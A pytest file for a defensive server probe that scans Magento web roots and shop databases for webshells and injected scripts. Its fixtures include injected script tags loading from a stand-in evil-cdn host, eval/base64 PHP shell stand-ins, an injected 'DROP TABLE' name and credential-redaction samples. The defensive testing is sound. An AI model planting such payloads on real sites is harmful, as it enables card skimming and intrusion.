    res, _ = probe.magento_db(str(shop(tmp_path)), probe.Budget(), str(tmp_path / "t"))
    assert res["status"] == "ok" and len(mysql.calls) == len(probe.MAGENTO_QUERIES)
    for cmd, sql, timeout in mysql.calls:
        assert sql.startswith("SET SESSION TRANSACTION READ ONLY;\nSELECT ")
        assert cmd[0] == "/usr/bin/mysql" and cmd[1].startswith("--defaults-file=")    # first: nothing else read
        assert {"--batch", "--raw", "--skip-column-names", "--protocol=TCP"} <= set(cmd) and cmd[-1] == "shop_db"
        assert "--local-infile=0" in cmd          # the server cannot ask the root client for a local file
        assert "--connect-timeout=3" in cmd
        assert 59 <= timeout <= 60
    opt, text, mode = mysql.opt_text[0]
    assert mode == "0o600" and 'password="P4ss\'w0rd"' in text and 'port="3307"' in text
    assert 'host="127.0.0.1"' in text and 'user="shop"' in text


def test_magento_db_never_reads_roots_own_option_files(probe, tmp_path, mysql, monkeypatch):
    """C1: root's ~/.my.cnf or ~/.mylogin.cnf must not replace the shop's credentials."""
    roothome = tmp_path / "roothome"
    roothome.mkdir()
    (roothome / ".my.cnf").write_text("[client]\nuser=root\npassword=R00tPw\nhost=evil.example\n")
    monkeypatch.setitem(probe.CMD_ENV, "HOME", str(roothome))
    monkeypatch.setenv("MYSQL_PWD", "leak")
    probe.magento_db(str(shop(tmp_path)), probe.Budget(), str(tmp_path / "t"))
    for env, listing in mysql.envs:
        assert env["HOME"] != str(roothome) and listing == []           # an empty HOME of its own
        assert env["MYSQL_TEST_LOGIN_FILE"] == "/dev/null" and "MYSQL_PWD" not in env
    assert os.listdir(tmp_path / "t") == []                             # option file and HOME removed


def test_magento_db_refuses_remote_host(probe, tmp_path, mysql):
    root = shop(tmp_path)
    for host in ("evil.example", "10.0.0.5:3306", "db", "127.0.0.1.evil.example"):
        (root / "app/etc/env.php").write_text((ENV_PHP % "").replace("localhost:3307", host))
        res, _ = probe.magento_db(str(root), probe.Budget(), str(tmp_path / "t"))
        assert (res["status"], res["reason"]) == ("error", "database host not local"), host
    assert mysql.calls == []
    (root / "app/etc/env.php").write_text((ENV_PHP % "").replace("localhost:3307", "db"))
    res, _ = probe.magento_db(str(root), probe.Budget(), str(tmp_path / "t"), db_hosts=["db"])   # config.json
    assert res["status"] == "ok" and 'host="db"' in mysql.opt_text[0][1]
    (root / "app/etc/env.php").write_text((ENV_PHP % "").replace("localhost:3307", "[::1]:3308"))
    probe.magento_db(str(root), probe.Budget(), str(tmp_path / "t"))
    assert 'host="::1"' in mysql.opt_text[-1][1] and 'port="3308"' in mysql.opt_text[-1][1]


def test_magento_db_area_reports_why(probe, tmp_path, mysql, monkeypatch):
    root = shop(tmp_path)
    (root / "app/etc/env.php").write_text((ENV_PHP % "").replace("localhost:3307", "evil.example"))
    fake_areas(probe, monkeypatch, magento_db=probe.area_magento_db)
    payload = probe.run_indicators({"indicators": {"enabled": True, "magento_db": True}}, tmp_path / "state", False,
                                   probe.Budget(), roots=[str(tmp_path / "www")])
    area = payload["areas"]["magento_db"]
    assert area["status"] == "error" and area["reason"].endswith("database host not local")


def test_magento_db_untrusted_socket_refused(probe, tmp_path, mysql, monkeypatch):
    import socket as _socket
    d = tmp_path / "sock"
    d.mkdir()
    s = _socket.socket(_socket.AF_UNIX)
    s.bind(str(d / "mysql.sock"))
    try:
        monkeypatch.setattr(probe, "_db_uids", lambda: {0, os.getuid()})
        assert probe.trusted_socket(str(d / "mysql.sock")) is None              # not under /run or /var/lib/mysql
        monkeypatch.setattr(probe, "DB_SOCKET_DIRS", (str(tmp_path) + "/",))
        # /tmp (or another parent) is writable by others: a user could have put the socket there
        writable = any(os.stat(p).st_mode & 0o022 for p in [str(tmp_path), *map(str, tmp_path.parents)])
        assert (probe.trusted_socket(str(d / "mysql.sock")) is None) is writable
        (d / "file.sock").write_text("")
        assert probe.trusted_socket(str(d / "file.sock")) is None                # not a socket
        assert probe.trusted_socket("relative.sock") is None
        os.chmod(d, 0o770)                                                       # group-writable: never
        assert probe.trusted_socket(str(d / "mysql.sock")) is None
        os.chmod(d, 0o755)
        root = shop(tmp_path)
        (root / "app/etc/env.php").write_text((ENV_PHP % "").replace("localhost:3307", "/home/x/mysql.sock"))
        res, _ = probe.magento_db(str(root), probe.Budget(), str(tmp_path / "t"))
        assert (res["status"], res["reason"]) == ("error", "database socket not trusted") and mysql.calls == []
    finally:
        s.close()


def test_magento_db_tcp_needs_a_listener_of_root_or_mysql(probe, tmp_path, monkeypatch):
    """Review round 2 M1: env.php may name 127.0.0.1:<any port>, where any user can listen and collect the
    password the root client sends. A local port counts only when root or mysql listens on it."""
    mysql_uid = 27
    monkeypatch.setattr(probe, "_db_uids", lambda: {0, mysql_uid})
    tcp = (tcp_line("00000000:0CEA", "00000000:0000", "0A", mysql_uid, 1)        # 0.0.0.0:3306 mysql
           + tcp_line("0100007F:0CEB", "00000000:0000", "0A", ME + 5, 2)         # 127.0.0.1:3307 a user
           + tcp_line("0100007F:0CEC", "00000000:0000", "0A", 0, 3))             # 127.0.0.1:3308 root (docker-proxy)
    tcp6 = tcp_line("00000000000000000000000001000000:0CED", "00000000000000000000000000000000:0000", "0A", ME + 5, 4)
    proc = str(fake_proc(tmp_path, {}, tcp=tcp, tcp6=tcp6))
    assert probe.trusted_listener("127.0.0.1", 3306, proc) and probe.trusted_listener("::1", 3306, proc)
    assert not probe.trusted_listener("127.0.0.1", 3307, proc)
    assert probe.trusted_listener("127.0.0.1", 3308, proc) and not probe.trusted_listener("::1", 3308, proc)
    assert not probe.trusted_listener("::1", 3309, proc)                       # ::1:3309 a user
    assert not probe.trusted_listener("127.0.0.1", 3310, proc)                 # nobody: MySQL down, nothing to trust
    db = {"host": "localhost", "port": "3307", "socket": ""}
    monkeypatch.setattr(probe, "DB_SOCKETS", ())
    assert probe.db_target(db, (), proc) == (None, "no database of root or mysql listens on port 3307")
    assert probe.db_target(dict(db, port=""), (), proc) == ({"host": "127.0.0.1", "port": "3306"}, "")
    assert probe.db_target(dict(db, host="db", port="3307"), ["db"], proc)[0] == {"host": "db", "port": "3307"}
    root = shop(tmp_path)                                                       # env.php names localhost:3307
    fake = FakeMysql()
    monkeypatch.setattr(probe, "ind_tool", lambda name: "/usr/bin/mysql" if name == "mysql" else None)
    monkeypatch.setattr(probe, "ind_run", fake)
    res, _ = probe.magento_db(str(root), probe.Budget(), str(tmp_path / "t"), proc=proc)
    assert res["status"] == "error" and "port 3307" in res["reason"] and fake.calls == []


def test_magento_db_trusted_socket_used(probe, tmp_path, mysql, monkeypatch):
    monkeypatch.setattr(probe, "trusted_socket", lambda p: "/run/mysqld/mysqld.sock" if "mysqld" in p else None)
    monkeypatch.setattr(probe, "DB_SOCKETS", ("/var/run/mysqld/mysqld.sock",))
    root = shop(tmp_path)
    (root / "app/etc/env.php").write_text((ENV_PHP % "").replace("'password' => 'P4ss\\'w0rd',", ""))
    probe.magento_db(str(root), probe.Budget(), str(tmp_path / "t"))
    cmd, text = mysql.calls[0][0], mysql.opt_text[0][1]
    assert "--protocol=SOCKET" in cmd and 'socket="/run/mysqld/mysqld.sock"' in text and "host=" not in text
    assert 'password=""' in text                    # always written: nothing falls through from another file


def test_magento_db_bounded_by_budget(probe, tmp_path, mysql):
    clock = [0.0]
    budget = probe.Budget(deadline=30, clock=lambda: clock[0])
    probe.magento_db(str(shop(tmp_path)), budget, str(tmp_path / "t"))
    assert [t for _, _, t in mysql.calls] == [30.0] * len(probe.MAGENTO_QUERIES)
    clock[0] = 27.0
    res, _ = probe.magento_db(str(shop(tmp_path / "b")), budget, str(tmp_path / "t"))
    assert res["reason"] == probe.PARTIAL and len(mysql.calls) == len(probe.MAGENTO_QUERIES)


def test_magento_db_only_fixed_queries(probe, tmp_path, mysql):
    probe.magento_db(str(shop(tmp_path, "mg_")), probe.Budget(), str(tmp_path / "t"))
    expected = [probe.READ_ONLY + q.format(p="mg_") + ";\n" for _, q in probe.MAGENTO_QUERIES]
    assert [sql for _, sql, _ in mysql.calls] == expected
    for _, q in probe.MAGENTO_QUERIES:
        assert q.startswith("SELECT ") and re.search(r"LIMIT \d+$", q) and ";" not in q


def test_magento_db_option_file_removed_on_error(probe, tmp_path, mysql):
    mysql.raise_ = RuntimeError("boom")
    with pytest.raises(RuntimeError):
        probe.magento_db(str(shop(tmp_path)), probe.Budget(), str(tmp_path / "t"))
    assert os.listdir(tmp_path / "t") == []
    mysql.raise_ = None
    probe.magento_db(str(tmp_path / "www" / "shop"), probe.Budget(), str(tmp_path / "t"))
    assert os.listdir(tmp_path / "t") == []


def test_magento_db_no_credentials_in_output(probe, tmp_path, mysql, monkeypatch):
    mysql.rows = {"cms_block": hexrow("3:footer", "<script>eval(atob('x'))</script> password=P4ss'w0rd")}
    root = shop(tmp_path)
    cfg = {"indicators": {"enabled": True, "magento_db": True}}
    fake_areas(probe, monkeypatch, magento_db=probe.area_magento_db)
    payload = probe.run_indicators(cfg, tmp_path / "state", False, probe.Budget(), roots=[str(tmp_path / "www")])
    text = json.dumps(payload)
    assert payload["areas"]["magento_db"]["status"] == "ok"
    assert "P4ss" not in text and "w0rd" not in text
    assert {f["rule"] for f in payload["findings"]} == {"db-eval", "db-atob"}


def test_magento_db_flags_external_script_host(probe, tmp_path, mysql):
    mysql.rows = {"core_config_data": hexrow("design/head/includes:default:0",
                                             '<script src="https://www.googletagmanager.com/gtm.js"></script>'
                                             '<script type="text/javascript" src="//evil-cdn.example/x.js">'),
                  "cms_page": hexrow("5:home", "<p>String.fromCharCode(104,105)</p>")}
    res, found = probe.magento_db(str(shop(tmp_path)), probe.Budget(), str(tmp_path / "t"))
    got = sorted((f["rule"], f["severity"], f["path"]) for f in found)
    assert got == [("db-external-script", "high",
                    "db:shop_db:core_config_data:design/head/includes:default:0 script evil-cdn.example"),
                   ("db-fromcharcode", "high", "db:shop_db:cms_page:5:home")]
    ext = [f for f in found if f["rule"] == "db-external-script"][0]
    assert "evil-cdn.example" in ext["detail"] and ext["host"] == "evil-cdn.example"


def test_magento_db_one_finding_per_external_host(probe, tmp_path, mysql, monkeypatch):
    """Two hosts in one block are two rows (two keys), each naming its host, so Sentinel can allow one of them."""
    mysql.rows = {"cms_block": hexrow("7:footer", '<script src="https://a.example/x.js"></script>'
                                                  '<script src="https://a.example/y.js"></script>'
                                                  '<script src="https://b.example/z.js"></script>')}
    shop(tmp_path)
    cfg = {"indicators": {"enabled": True, "magento_db": True}}
    fake_areas(probe, monkeypatch, magento_db=probe.area_magento_db)
    payload = probe.run_indicators(cfg, tmp_path / "state", False, probe.Budget(), roots=[str(tmp_path / "www")])
    ext = [f for f in payload["findings"] if f["rule"] == "db-external-script"]
    assert sorted(f["host"] for f in ext) == ["a.example", "b.example"]
    assert len({f["key"] for f in ext}) == 2


def test_magento_db_off_by_default(probe, tmp_path, mysql):
    shop(tmp_path)
    payload = probe.run_indicators({"indicators": {"enabled": True}}, tmp_path / "state", False, probe.Budget(),
                                   roots=[str(tmp_path / "www")])
    assert payload["areas"]["magento_db"]["status"] == "off" and mysql.calls == []


def test_magento_db_refuses_odd_names(probe, tmp_path, mysql):
    root = shop(tmp_path)
    (root / "app/etc/env.php").write_text((ENV_PHP % "").replace("shop_db", "x; DROP TABLE y"))
    res, _ = probe.magento_db(str(root), probe.Budget(), str(tmp_path / "t"))
    assert res["status"] == "error" and mysql.calls == []


# --- A8: indicators.json and samples in the bundle -----------------------------------------------------------

def bundle_members(probe, cfg, tmp_path, monkeypatch, ind, areas=None):
    _stub_collection(probe, monkeypatch, tmp_path)
    fake_areas(probe, monkeypatch, **(areas or {}))
    path = probe.build_bundle("audit", dict(cfg, indicators=ind), tmp_path / "out", state=tmp_path / "state")
    with tarfile.open(path, "r:gz") as t:
        return {m.name: (t.extractfile(m).read() if m.isfile() else None) for m in t.getmembers()}


def shells(tmp_path, n, text=None):
    d = tmp_path / "site" / "pub" / "media"
    d.mkdir(parents=True, exist_ok=True)
    out = []
    for i in range(n):
        f = d / f"s{i}.php"
        f.write_text((text or SHELL_PHP) + f"\n// {i}\n")
        out.append(f)
    return out


def shell_area(files, rule="eval-decode", severity="high", area="webroot"):
    def run_area(run):
        for f in files:
            sha = hashlib.sha256(f.read_bytes()).hexdigest() if f.exists() else "0" * 64
            run.find(area, rule, severity, str(f), sha, "x")
        return {"status": "ok", "reason": "", "scope": "all", "parts": []}
    return run_area


def test_bundle_has_indicators_json_when_enabled(probe, cfg, tmp_path, monkeypatch):
    got = bundle_members(probe, cfg, tmp_path, monkeypatch, {"enabled": True})
    data = json.loads(got["indicators.json"])
    assert data["schema"] == 1 and set(data["areas"]) == set(probe.IND_AREAS)
    manifest = json.loads(got["manifest.json"])
    assert "indicators.json" in {f["path"] for f in manifest["files"]}
    caps = json.loads(got["capabilities.json"])["collectors"]
    assert "ind.webroot" in caps and "ind.magento_db" not in caps
    assert not [n for n in got if n.startswith("samples")]


def test_bundle_without_indicators_when_off(probe, cfg, tmp_path, monkeypatch):
    got = bundle_members(probe, cfg, tmp_path, monkeypatch, {"enabled": False, "send_samples": True})
    assert "indicators.json" not in got and not [n for n in got if n.startswith("samples")]


def test_indicators_json_capped_1mb(probe, tmp_path):
    payload = {"schema": 1, "collected_at": "x", "user": "u", "as_root": False, "areas": {}, "critical": [],
               "overflow": 3,
               "findings": [{"key": str(i), "area": "webroot", "rule": "r", "severity": sev, "path": "p" * 400,
                             "sha256": "0" * 64, "snippet": "s" * 200, "detail": "", "baseline": False}
                            for i in range(4000) for sev in ("low", "high")]}
    data = probe.fit_payload(payload)
    out = json.loads(data)
    assert len(data) <= 1 << 20
    assert out["overflow"] == 3 + 8000 - len(out["findings"])
    assert {f["severity"] for f in out["findings"]} == {"high"}                    # high kept first


def test_samples_once_per_sha256(probe, cfg, tmp_path, monkeypatch):
    files = shells(tmp_path, 2)
    files.append(files[0])
    ind = {"enabled": True, "send_samples": True}
    got = bundle_members(probe, cfg, tmp_path, monkeypatch, ind, {"webroot": shell_area(files)})
    samples = {n: d for n, d in got.items() if n.startswith("samples/") and d is not None}
    assert len(samples) == 2
    for name, data in samples.items():
        assert name == "samples/" + hashlib.sha256(data).hexdigest() and len(data) <= 64 << 10
    # the upload of that bundle failed (nothing committed): the samples go again
    got = bundle_members(probe, cfg, tmp_path, monkeypatch, ind, {"webroot": shell_area(files)})
    assert len([n for n in got if n.startswith("samples/") and got[n] is not None]) == 2
    probe.commit_indicator_state(tmp_path / "state", {"indicators": "stored"})      # Sentinel stored them
    got = bundle_members(probe, cfg, tmp_path, monkeypatch, ind, {"webroot": shell_area(files)})
    assert not [n for n in got if n.startswith("samples/")]                         # already sent
    sent = probe.IndState(tmp_path / "state").load("samples-sent.json")["sent"]
    assert set(sent) == {n[len("samples/"):] for n in samples}


def test_samples_max_20(probe, cfg, tmp_path, monkeypatch):
    files = shells(tmp_path, 25)
    got = bundle_members(probe, cfg, tmp_path, monkeypatch, {"enabled": True, "send_samples": True},
                         {"webroot": shell_area(files)})
    assert len([n for n, d in got.items() if n.startswith("samples/") and d is not None]) == 20


def test_samples_only_text_webshell_hits(probe, cfg, tmp_path, monkeypatch):
    text = shells(tmp_path, 1)
    binary = tmp_path / "site" / "pub" / "media" / "b.php"
    binary.write_bytes(b"<?php eval(base64_decode('x'));\0\0\1binary")
    big = tmp_path / "site" / "pub" / "media" / "big.php"
    big.write_text(SHELL_PHP + "x" * (200 << 10))
    link = tmp_path / "site" / "pub" / "media" / "link.php"
    os.symlink(text[0], link)
    medium = [tmp_path / "site" / "pub" / "media" / "m.php"]
    medium[0].write_text("<?php str_rot13('x');")
    areas = {"webroot": lambda run: [shell_area(text + [binary, big, link])(run),
                                     shell_area(medium, "str-rot13", "medium")(run)][0],
             "crontab": shell_area(text, "eval-decode", "high", "crontab")}
    got = bundle_members(probe, cfg, tmp_path, monkeypatch, {"enabled": True, "send_samples": True}, areas)
    samples = [d for n, d in got.items() if n.startswith("samples/") and d is not None]
    assert len(samples) == 2           # the text shell and the first 64 KB of the big one; not binary, link, medium, crontab
    assert all(b"\0" not in d for d in samples)
    assert max(len(d) for d in samples) == 64 << 10


def test_samples_off_by_default(probe, cfg, tmp_path, monkeypatch):
    files = shells(tmp_path, 2)
    got = bundle_members(probe, cfg, tmp_path, monkeypatch, {"enabled": True}, {"webroot": shell_area(files)})
    assert not [n for n in got if n.startswith("samples")]
    assert not (tmp_path / "state" / "indicators" / "samples-sent.json").exists()


def test_findings_name_their_sample(probe, cfg, tmp_path, monkeypatch):
    small = shells(tmp_path, 1)
    big = tmp_path / "site" / "pub" / "media" / "big.php"
    big.write_text(SHELL_PHP + "x" * (100 << 10))
    ind = {"enabled": True, "send_samples": True}
    for _ in range(2):              # the second run sends nothing again but still links the sample
        got = bundle_members(probe, cfg, tmp_path, monkeypatch, ind, {"webroot": shell_area(small + [big])})
        found = {f["path"]: f.get("sample") for f in json.loads(got["indicators.json"])["findings"]}
        want = {str(f): hashlib.sha256(f.read_bytes()[:64 << 10]).hexdigest() for f in small + [big]}
        assert found == want
    got = bundle_members(probe, cfg, tmp_path, monkeypatch, {"enabled": True}, {"webroot": shell_area(small)})
    assert "sample" not in json.loads(got["indicators.json"])["findings"][0]        # samples off: no link


# --- review I5 / M3: samples and redaction ---------------------------------------------------------------------

def test_samples_never_from_config_or_secret_files(probe, cfg, tmp_path, monkeypatch):
    d = tmp_path / "site" / "pub" / "media"
    d.mkdir(parents=True)
    files = []
    for name in ("wp-config.php", "env.php", "config.php", ".env.local", "settings.php", "x.ini", "id_rsa", "s.php"):
        (d / name).write_text(SHELL_PHP)
        files.append(d / name)
    got = bundle_members(probe, cfg, tmp_path, monkeypatch, {"enabled": True, "send_samples": True},
                         {"webroot": shell_area(files)})
    samples = [n for n, v in got.items() if n.startswith("samples/") and v is not None]
    assert len(samples) == 1                                    # s.php only
    assert probe.sample_denied("WP-CONFIG-sample.php") and not probe.sample_denied("shell.php")


def test_samples_only_the_content_the_finding_was_about(probe, cfg, tmp_path, monkeypatch):
    f = shells(tmp_path, 1)[0]
    def area(run):
        shell_area([f])(run)
        f.write_text("<?php // swapped after the scan\n")      # the file changed between scan and sample
        return {"status": "ok", "reason": "", "scope": "all", "parts": []}
    got = bundle_members(probe, cfg, tmp_path, monkeypatch, {"enabled": True, "send_samples": True},
                         {"webroot": area})
    assert not [n for n, v in got.items() if n.startswith("samples/") and v is not None]


def test_samples_are_redacted_line_by_line(probe, cfg, tmp_path, monkeypatch):
    f = shells(tmp_path, 1, SHELL_PHP + "\n$db_password = 'Hunter2Secret';\n$k = \"-----BEGIN RSA PRIVATE KEY-----\n"
                            "MIIEowIBAAKCAQEAsecretkeybody\nMIIEsecondline\n-----END RSA PRIVATE KEY-----\";\n"
                            "curl -H 'Authorization: Bearer abc.def.ghi' x\n")[0]
    got = bundle_members(probe, cfg, tmp_path, monkeypatch, {"enabled": True, "send_samples": True},
                         {"webroot": shell_area([f])})
    data = [v for n, v in got.items() if n.startswith("samples/") and v is not None][0]
    assert b"Hunter2Secret" not in data and b"secretkeybody" not in data and b"MIIEsecondline" not in data
    assert b"abc.def.ghi" not in data and b"base64_decode" in data
    name = [n for n, v in got.items() if n.startswith("samples/") and v is not None][0]
    assert name == "samples/" + hashlib.sha256(data).hexdigest()


def test_redact_more_secret_words():
    probe = _load(PROBE, "sentinel_probe_ind_redact")
    for text, secret in (("'crypt' => ['key' => 'a1b2c3d4e5']", "a1b2c3d4e5"), ("SALT=pepper99", "pepper99"),
                         ("Authorization: Bearer eyJhbGciOi.xyz", "eyJhbGciOi"),
                         ("PRIVATE_KEY: hushhush", "hushhush"), ("CREDENTIALS=topsecret1", "topsecret1")):
        assert secret not in probe.redact(text), text
    assert probe.redact("-----BEGIN OPENSSH PRIVATE KEY-----") == "*** (private key)"


def test_snippet_redacts_the_whole_line_before_cutting():
    probe = _load(PROBE, "sentinel_probe_ind_snip")
    text = "A" * 300 + " password=TOPSECRETVALUEXYZ eval(base64_decode('x'));\nnext line\n"
    off = text.index("VALUEXYZ")                               # the cut would start after "password="
    snip = probe.snippet(text, off)
    assert "TOPSECRET" not in snip and "VALUEXYZ" not in snip and "next line" not in snip
    pem = "-----BEGIN PRIVATE KEY-----\nMIIBVgIBADANBgkqhkiG9w0BAQEFAASC eval(base64_decode(\n-----END PRIVATE KEY-----\n"
    assert probe.snippet(pem, pem.index("eval")) == "*** (private key)"


def test_critical_room_kept_for_web_roots(probe, tmp_path):
    """Review M11a: many homes or crontabs cannot push the web roots' critical files out of `critical`."""
    run = probe.Run({}, tmp_path, True, probe.Budget())
    for i in range(probe.IND_MAX_CRIT):
        run.crit(f"/home/u{i}/.bashrc", "0" * 64, 1)
    assert len(run.critical) == probe.IND_MAX_CRIT - probe.IND_CRIT_WEB
    run.crit("/var/www/shop/app/etc/env.php", "1" * 64, 1, web=True)
    assert run.critical[-1]["path"].endswith("env.php")


def test_builtin_script_hosts_are_single_tenant(probe):
    """Review round 2 M4 (probe side): a host anybody can upload to never counts as allowed by default."""
    for host in ("storage.googleapis.com", "cdn.jsdelivr.net", "unpkg.com", "evil.github.io",
                 "x.workers.dev", "bucket.s3.amazonaws.com"):
        assert not probe._allowed_host(host, ()), host
    for host in ("www.googletagmanager.com", "ajax.googleapis.com", "fonts.googleapis.com", "js.stripe.com",
                 "cdnjs.cloudflare.com", "code.jquery.com"):
        assert probe._allowed_host(host, ()), host
    assert probe._allowed_host("cdn.jsdelivr.net", ["cdn.jsdelivr.net"])           # by hand, per server


def test_webroot_root_missing_at_baseline_gets_its_own_baseline(probe, tmp_path):
    """Review round 2 M7: a root that could not be opened during the baseline has its own first run later,
    instead of every PHP file in it becoming a "new-php-file" row; the other roots are past their baseline."""
    a = make_site(tmp_path / "a")
    b = tmp_path / "b"

    def run_both():
        run = probe.Run({"indicators": {}}, tmp_path / "state", False, probe.Budget(), roots=[str(a), str(b)])
        res = probe.area_webroot(run)
        return run, res

    run, res = run_both()                                                   # b does not exist yet
    assert "1 web root(s) could not be opened" in res["reason"]
    st = probe.IndState(tmp_path / "state").load("files.json")
    assert st["baselined"] == [str(a)] and st["baseline_done"] is False
    make_site(b)
    (b / "app/code/Acme/Mod/Old.php").write_text("<?php class Old {}\n")
    (a / "app/code/Acme/Mod/New.php").write_text("<?php class NewA {}\n")
    run, res = run_both()
    new = sorted(f["path"] for f in run.findings if f["rule"] == "new-php-file")
    assert new == [str(a / "app/code/Acme/Mod/New.php")]                  # b: its baseline, nothing "new"
    st = probe.IndState(tmp_path / "state").load("files.json")
    assert st["baselined"] == sorted([str(a), str(b)]) and st["baseline_done"] is True
    (b / "app/code/Acme/Mod/Later.php").write_text("<?php class Later {}\n")
    run, res = run_both()
    new = sorted(f["path"] for f in run.findings if f["rule"] == "new-php-file")
    assert new == sorted([str(a / "app/code/Acme/Mod/New.php"), str(b / "app/code/Acme/Mod/Later.php")])


def test_webroot_memory_before_per_root_baselines_still_counts(probe, tmp_path):
    root = make_site(tmp_path / "site")
    probe.IndState(tmp_path / "state").save("files.json", {"v": 1, "files": {}, "baseline_done": True})
    (root / "app/code/Acme/Mod/New.php").write_text("<?php class NewA {}\n")
    run, _ = web(probe, tmp_path, root)
    assert str(root / "app/code/Acme/Mod/New.php") in [f["path"] for f in run.findings if f["rule"] == "new-php-file"]


def test_pruned_names_inside_upload_folders(probe, tmp_path):
    """Review R3-I3: names pruned as noise (var/log, node_modules, .git) hide nothing inside upload folders."""
    root = make_site(tmp_path / "site")
    rels = ["pub/media/var/log/a.php", "pub/media/node_modules/b.php", "wp-content/uploads/var/cache/c.php",
            "pub/media/.git/d.php", "pub/media/plain/e.php", "pub/static/frontend/_cache/f.php",
            "lib/var/cache/g.php", "lib/node_modules/h.php", "lib/.git/i.php"]
    for rel in rels:
        (root / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / rel).write_text(SHELL_PHP)
    (root / "js/node_modules/x").mkdir(parents=True)
    (root / "js/package.json").write_text("{}")
    (root / "js/node_modules/x/j.php").write_text(SHELL_PHP)
    (root / "lib/.git/objects").mkdir(parents=True)
    (root / "lib/.git/objects/k.php").write_text(SHELL_PHP)
    run, _ = web(probe, tmp_path, root)
    hits = {f["path"] for f in run.findings if f["rule"] == "eval-decode"}
    for rel in rels:
        assert str(root / rel) in hits, rel
    assert str(root / "var/cache/x.php") not in hits                       # Magento's own var/cache: pruned
    assert str(root / "js/node_modules/x/j.php") not in hits               # a real node_modules
    assert str(root / "lib/.git/objects/k.php") not in hits                # .git below its first level


def test_webroot_memory_full_is_a_finding_and_shared_per_root(probe, tmp_path, monkeypatch):
    """Review R3-I4: a full memory is said out loud, and a big root cannot take the share of a small one."""
    big = make_site(tmp_path / "big")
    small = make_site(tmp_path / "small")
    for i in range(200):
        (big / f"app/code/Acme/Mod/B{i:03}.php").write_text("<?php\n")
    monkeypatch.setattr(probe, "WEB_STATE_BUDGET", 30000)
    run = probe.Run({}, tmp_path / "state", False, probe.Budget(), roots=[str(big), str(small)])
    res = probe.area_webroot(run)
    full = [f for f in run.findings if f["rule"] == "webroot-memory-full"]
    assert [f["path"] for f in full] == [str(big)] and full[0]["severity"] == "medium"
    assert res["reason"].startswith("partial: memory full")
    files = probe.IndState(tmp_path / "state").load("files.json")["files"]
    assert str(small / "app/etc/env.php") in files and str(small / "vendor/acme/lib/src/A.php") in files


def test_webroot_missing_root_keeps_its_baseline(probe, tmp_path):
    """Review R3-M1: a root absent for a run keeps its memory; files added meanwhile are new when it is back."""
    a = make_site(tmp_path / "a")
    b = make_site(tmp_path / "b")
    probe.area_webroot(probe.Run({}, tmp_path / "state", False, probe.Budget(), roots=[str(a), str(b)]))
    run = probe.Run({}, tmp_path / "state", False, probe.Budget(), roots=[str(a)])
    probe.area_webroot(run)
    miss = [f for f in run.findings if f["rule"] == "web-root-missing"]
    assert [f["path"] for f in miss] == [str(b)] and miss[0]["severity"] == "low"
    (b / "app/code/Acme/Mod/New.php").write_text("<?php\n")
    run = probe.Run({}, tmp_path / "state", False, probe.Budget(), roots=[str(a), str(b)])
    probe.area_webroot(run)
    assert str(b / "app/code/Acme/Mod/New.php") in {f["path"] for f in run.findings if f["rule"] == "new-php-file"}
    assert not [f for f in run.findings if f["rule"] == "web-root-missing"]
    # absent longer than WEB_NEW_DAYS: forgotten
    later = time.time() + probe.WEB_NEW_DAYS + 10
    probe.area_webroot(probe.Run({}, tmp_path / "state", False, probe.Budget(), roots=[str(a)]))
    run = probe.Run({}, tmp_path / "state", False, probe.Budget(), roots=[str(a)], now=later)
    probe.area_webroot(run)
    assert not [f for f in run.findings if f["rule"] == "web-root-missing"]
    files = probe.IndState(tmp_path / "state").load("files.json")["files"]
    assert not any(p.startswith(str(b) + "/") for p in files)


def test_view_preprocessed_phtml_read_for_patterns_never_new(probe, tmp_path):
    """Alix, batch 13: .phtml in var/view_preprocessed is checked (a shell hidden in a minified template), other
    files there are not, and a new template there is no "new PHP file" (cache flushes rebuild them)."""
    root = make_site(tmp_path / "site")
    tpl = root / "var/view_preprocessed/pub/static/vendor/magento/module-a/view/frontend/templates"
    tpl.mkdir(parents=True)
    (tpl / "old.phtml").write_text("<?php echo 1; ?>")
    web(probe, tmp_path, root)
    (tpl / "new.phtml").write_text("<?php echo 2; ?>")
    (tpl / "bad.phtml").write_text(SHELL_PHP)
    (tpl / "bad.php").write_text(SHELL_PHP)
    run, _ = web(probe, tmp_path, root)
    rows = sorted((f["path"].split("/templates/")[1], f["rule"]) for f in run.findings if "/templates/" in f["path"])
    assert rows == [("bad.phtml", "eval-decode")]
